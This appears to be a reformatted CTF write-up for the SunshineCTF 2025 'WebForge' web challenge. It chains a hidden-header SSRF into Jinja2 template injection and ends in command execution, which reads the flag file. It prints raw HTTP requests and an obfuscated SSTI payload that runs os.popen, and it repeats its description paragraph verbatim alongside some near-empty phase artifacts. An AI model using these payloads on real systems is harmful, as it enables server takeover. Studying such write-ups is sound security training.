# WebForge

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AD5FB04E6DB285D4`
> Repository: SunshineCTF/SunshineCTF-2025-Public
> Original path: Web/WebForge/writeup.md
> Source: https://github.com/SunshineCTF/SunshineCTF-2025-Public/blob/2298771a7313a38d5bfbdca94f558b75b9eaf1ac/Web/WebForge/writeup.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** SunshineCTF 2025 Public
**Difficulty:** 

## Description

We see a simple index page, without much functionality. when we go to /fetch we get an error about a header. if we go on github and find a header wordlist and fuzz our headers with the true value we see the expected header is allow: true This tells us we need to send a POST request with a body that passes in a URL. We need to set the Content-Type of our request to application/x-www-form-urlencoded because this is a form. This shouldn't increase the difficulty of the challenge, LLMs exist... after fuzzing port ranges we see port 3000 gets a hit We have SSTI url=http://127.0.0.1:3000/admin?template={{7*7}} Let's go online and find a one-shot RCE since we know this is Flask (response headers have Werkzeug/3.1.3 in them.) When we try a simple RCE we get this message: url=http%3a%2f%2f127.0.0.1%3a3000%2fadmin%3ftemplate%3dsendPayload(%22%7b%7bimport('subprocess').check_call('id')%20%7d%7d%22)

## Concept

We see a simple index page, without much functionality. when we go to /fetch we get an error about a header. if we go on github and find a header wordlist and fuzz our headers with the true value we see the expected header is allow: true This tells us we need to send a POST request with a body that passes in a URL. We need to set the Content-Type of our request to application/x-www-form-urlencoded because this is a form. This shouldn't increase the difficulty of the challenge, LLMs exist... after fuzzing port ranges we see port 3000 gets a hit We have SSTI url=http://127.0.0.1:3000/admin?template={{7*7}} Let's go online and find a one-shot RCE since we know this is Flask (response headers have Werkzeug/3.1.3 in them.) When we try a simple RCE we get this message: url=http%3a%2f%2f127.0.0.1%3a3000%2fadmin%3ftemplate%3dsendPayload(%22%7b%7bimport('subprocess').check_call('id')%20%7d%7d%22)

## Objective

Reproduce the documented solution for WebForge and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
User-agent: *
Disallow: /admin
Disallow: /fetch

# internal SSRF testing tool requires special auth header to be set to 'true'

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:

            
            Fetch

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
POST /fetch HTTP/1.1
Host: YOURS_HERE FOR CTFD
allow: true
Content-Type: application/x-www-form-urlencoded
Content-Length: 26

url=http://127.0.0.1:FUZZ/

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
Missing ?template= parameter in the URL

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
POST /fetch HTTP/1.1
Host: YOUR CTFD HOST HERE
allow: true
Content-Type: application/x-www-form-urlencoded
Content-Length: 130

url=http%3a%2f%2f127.0.0.1%3a3000%2fadmin%3ftemplate%3dsendPayload(%22%7b%7b__import__('subprocess').check_call('id')%20%7d%7d%22)

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
http%3A%2F%2Flocalhost%3A3000%2Fadmin?template={{request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fbuiltins\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fimport\x5f\x5f')('os')|attr('popen')('cat /app/flag\x2etxt')|attr('read')()}}

## Source

- Repository: `SunshineCTF/SunshineCTF-2025-Public`
- Path: `Web/WebForge/writeup.md`
- Commit: `2298771a7313a38d5bfbdca94f558b75b9eaf1ac`
- URL: https://github.com/SunshineCTF/SunshineCTF-2025-Public/blob/2298771a7313a38d5bfbdca94f558b75b9eaf1ac/Web/WebForge/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
